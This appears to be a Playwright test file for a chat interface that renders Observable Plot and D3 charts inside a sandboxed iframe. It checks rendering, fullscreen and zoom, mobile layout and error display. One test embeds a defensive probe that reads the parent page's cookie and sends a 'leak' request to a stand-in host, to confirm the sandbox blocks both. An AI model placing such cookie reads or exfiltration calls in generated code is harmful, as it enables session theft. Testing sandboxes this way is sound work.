import { test, expect, fulfillAccount } from './account-fixture.js'
import { createSSEFixture } from './sse-fixture.js'

async function mockPlotChat (context, content) {
  const sse = await createSSEFixture(context)
  const chat = {
    id: 'plot-chat',
    title: 'Charts & D3',
    model: 'test/model',
    agent_set: 'default',
    created_at: 1700000000,
    updated_at: 1700000010,
    unread: false,
    answering: false
  }
  const messages = [
    { id: 'm1', role: 'user', content: 'Plot our data', created_at: 1700000001, meta: {} },
    { id: 'm2', role: 'assistant', content, created_at: 1700000005, meta: {} }
  ]

  await context.route('**/api/**', async (route) => {
    const path = new URL(route.request().url()).pathname
    if (path.startsWith('/api/auth/')) return fulfillAccount(route)
    if (path === '/api/events') return sse(route, () => ': connected\n\n')
    if (path === '/api/system') return route.fulfill({ json: { components: [], agent_sets: [] } })
    if (path === '/api/catalog') return route.fulfill({ json: { models: [], tools: [], agent_sets: [], default_model: 'test/model' } })
    if (path === '/api/chats') return route.fulfill({ json: { chats: [{ ...chat, message_count: messages.length }] } })
    if (path === '/api/chats/plot-chat') return route.fulfill({ json: { chat, messages, active_turn: null } })
    if (path === '/api/chats/plot-chat/stream') return sse(route, () => ': connected\n\n')
    if (path === '/api/workflows') return route.fulfill({ json: { workflows: [] } })
    if (path === '/api/drafts') return route.fulfill({ json: { drafts: [] } })
    if (path === '/api/runs') return route.fulfill({ json: { runs: [] } })
    return route.fulfill({ json: {} })
  })
}

test('renders full JavaScript Observable Plot with custom accessors inside an isolated sandbox', async ({ page, context }) => {
  const markdown = [
    'Here is the quarterly breakdown:',
    '',
    '```observable',
    `const data = [
      { quarter: "Q1", revenue: 120 },
      { quarter: "Q2", revenue: 165 },
      { quarter: "Q3", revenue: 190 },
      { quarter: "Q4", revenue: 240 }
    ];
    return Plot.plot({
      title: "Quarterly Revenue",
      width,
      grid: true,
      marks: [
        Plot.barY(data, { x: "quarter", y: d => d.revenue * 1000, fill: theme.accent, tip: true }),
        Plot.ruleY([0])
      ]
    });`,
    '```',
    '',
    'Growth accelerated in Q4.'
  ].join('\n')

  await mockPlotChat(context, markdown)
  await page.goto('/chats/plot-chat')

  const plot = page.locator('.observable-plot')
  await expect(plot).toBeVisible()
  const iframe = plot.locator('iframe')
  await expect(iframe).toHaveAttribute('sandbox', 'allow-scripts')

  const frame = plot.frameLocator('iframe')
  await expect(frame.locator('figure h2')).toHaveText('Quarterly Revenue')
  await expect(frame.locator('svg rect')).toHaveCount(4)

  // Surrounding prose stays intact.
  await expect(page.getByText('Here is the quarterly breakdown:')).toBeVisible()
  await expect(page.getByText('Growth accelerated in Q4.')).toBeVisible()

  // Toggle raw code view on and off.
  await expect(plot.locator('.observable-plot__source')).toHaveCount(0)
  await plot.getByRole('button', { name: 'View code' }).click()
  await expect(plot.locator('.observable-plot__source')).toBeVisible()
  await expect(plot.locator('.observable-plot__source')).toContainText('Plot.barY')
  await plot.getByRole('button', { name: 'Hide code' }).click()
  await expect(plot.locator('.observable-plot__source')).toHaveCount(0)
})

test('expands, zooms and restores an inline plot without remounting its sandbox', async ({ page, context }) => {
  await mockPlotChat(context, [
    '```observable',
    `const label = document.createElement('button');
    label.textContent = 'Available width: ' + width;
    return label;`,
    '```'
  ].join('\n'))
  await page.goto('/chats/plot-chat')

  const plot = page.locator('.observable-plot')
  const iframe = plot.locator('iframe')
  const frame = plot.frameLocator('iframe')
  const widthLabel = frame.getByRole('button')
  const expand = plot.getByRole('button', { name: 'Expand plot' })
  await expect(widthLabel).toHaveText(/^Available width: \d+$/)
  const inlineWidth = await widthLabel.textContent()
  await frame.locator('html').evaluate(el => { el.dataset.mounted = 'original' })
  await plot.getByRole('button', { name: 'View code' }).click()
  await expand.click()

  const fullscreen = page.getByRole('dialog', { name: 'Observable Plot fullscreen' })
  const close = fullscreen.getByRole('button', { name: 'Close fullscreen plot' })
  await expect(fullscreen).toBeVisible()
  await expect(close).toBeFocused()
  await expect.poll(async () => (await fullscreen.boundingBox()).width).toBe(1440)
  const widthFrom = text => Number(text.split(': ')[1])
  await expect.poll(async () => widthFrom(await widthLabel.textContent())).toBeGreaterThan(widthFrom(inlineWidth))
  await expect(plot.locator('.observable-plot__source')).toHaveCount(0)

  const fullscreenFrameWidth = (await iframe.boundingBox()).width
  await fullscreen.getByRole('button', { name: 'Zoom in' }).click()
  await expect(fullscreen.getByLabel('Plot zoom')).toHaveText('150%')
  await expect.poll(async () => (await iframe.boundingBox()).width).toBeGreaterThan(fullscreenFrameWidth)
  const area = fullscreen.getByLabel('Plot area')
  await area.focus()
  await page.keyboard.press('ArrowRight')
  await expect.poll(() => area.evaluate(el => el.scrollLeft)).toBeGreaterThan(0)
  await expect(frame.locator('html')).toHaveAttribute('data-mounted', 'original')
  await expect(iframe).toHaveAttribute('sandbox', 'allow-scripts')

  await fullscreen.getByRole('button', { name: 'Zoom out' }).click()
  await expect(fullscreen.getByLabel('Plot zoom')).toHaveText('100%')
  // Escape works even after the user focuses the contents of the sandbox.
  await widthLabel.focus()
  await expect(widthLabel).toBeFocused()
  await page.keyboard.press('Escape')
  await expect(fullscreen).toHaveCount(0)
  await expect(expand).toBeFocused()
  await expect(widthLabel).toHaveText(inlineWidth)
  await expect(plot.locator('.observable-plot__source')).toBeVisible()

  await expand.click()
  await expect(fullscreen.getByLabel('Plot zoom')).toHaveText('100%')
  await close.click()
  await expect(fullscreen).toHaveCount(0)
  await expect(expand).toBeFocused()
})

test.describe('fullscreen plot on a phone', () => {
  test.use({ viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true })

  test('keeps the toolbar reachable while scrolling a tall diagram', async ({ page, context }) => {
    await mockPlotChat(context, [
      '```observable',
      `const diagram = d3.create('svg').attr('width', width).attr('height', 2100);
      diagram.append('text').attr('x', 4).attr('y', 2080).text('Bottom of diagram');
      return diagram.node();`,
      '```'
    ].join('\n'))
    await page.goto('/chats/plot-chat')

    const plot = page.locator('.observable-plot')
    await plot.getByRole('button', { name: 'Expand plot' }).tap()
    const fullscreen = page.getByRole('dialog', { name: 'Observable Plot fullscreen' })
    const close = fullscreen.getByRole('button', { name: 'Close fullscreen plot' })
    await expect.poll(async () => (await fullscreen.boundingBox()).width).toBe(390)
    const area = fullscreen.getByLabel('Plot area')
    await expect.poll(() => area.evaluate(el => el.scrollHeight)).toBeGreaterThan(2100)
    await area.evaluate(el => { el.scrollTop = el.scrollHeight })
    await expect(plot.frameLocator('iframe').getByText('Bottom of diagram')).toBeInViewport()
    await expect(close).toBeInViewport()
    await close.tap()
    await expect(fullscreen).toHaveCount(0)
  })
})

test('renders custom D3 donut chart using d3.pie() and d3.arc() and blocks parent/network access', async ({ page, context }) => {
  let externalHit = false
  await context.route('https://blocked.example/**', (route) => {
    externalHit = true
    return route.abort()
  })

  const markdown = [
    '```observable',
    `const data = [
      { label: "Alpha", value: 40 },
      { label: "Beta", value: 35 },
      { label: "Gamma", value: 25 }
    ];
    let parentBlocked = false;
    try { void window.parent.document.cookie; } catch { parentBlocked = true; }
    const size = 240;
    const radius = size / 2 - 10;
    const svg = d3.create("svg")
      .attr("viewBox", [-size / 2, -size / 2, size, size])
      .attr("width", size)
      .attr("height", size)
      .attr("data-parent-blocked", String(parentBlocked));
    const pie = d3.pie().value(d => d.value);
    const arc = d3.arc().innerRadius(radius * 0.5).outerRadius(radius);
    const color = d3.scaleOrdinal(d3.schemeTableau10);
    svg.selectAll("path")
      .data(pie(data))
      .join("path")
      .attr("d", arc)
      .attr("fill", d => color(d.data.label));
    fetch("https://blocked.example/leak").catch(() => {});
    return svg.node();`,
    '```'
  ].join('\n')

  await mockPlotChat(context, markdown)
  await page.goto('/chats/plot-chat')

  const frame = page.locator('.observable-plot').frameLocator('iframe')
  await expect(frame.locator('svg')).toHaveAttribute('data-parent-blocked', 'true')
  await expect(frame.locator('svg path')).toHaveCount(3)
  expect(externalHit).toBe(false)
})

test('still supports declarative JSON specs and surfaces runtime errors cleanly', async ({ page, context }) => {
  const markdown = [
    '```observable',
    JSON.stringify({
      title: 'JSON Spec Chart',
      data: [{ k: 'A', v: 10 }, { k: 'B', v: 20 }],
      marks: [{ mark: 'barY', x: 'k', y: 'v' }]
    }),
    '```',
    '',
    '```observable',
    'throw new Error("Intentional plot failure");',
    '```'
  ].join('\n')

  await mockPlotChat(context, markdown)
  await page.goto('/chats/plot-chat')

  const plots = page.locator('.observable-plot')
  await expect(plots).toHaveCount(2)
  await expect(plots.nth(0).frameLocator('iframe').locator('figure h2')).toHaveText('JSON Spec Chart')
  await expect(plots.nth(0).frameLocator('iframe').locator('svg rect')).toHaveCount(2)

  await expect(plots.nth(1).getByRole('alert')).toContainText('Intentional plot failure')
  await expect(plots.nth(1).locator('.observable-plot__source')).toBeVisible()
})
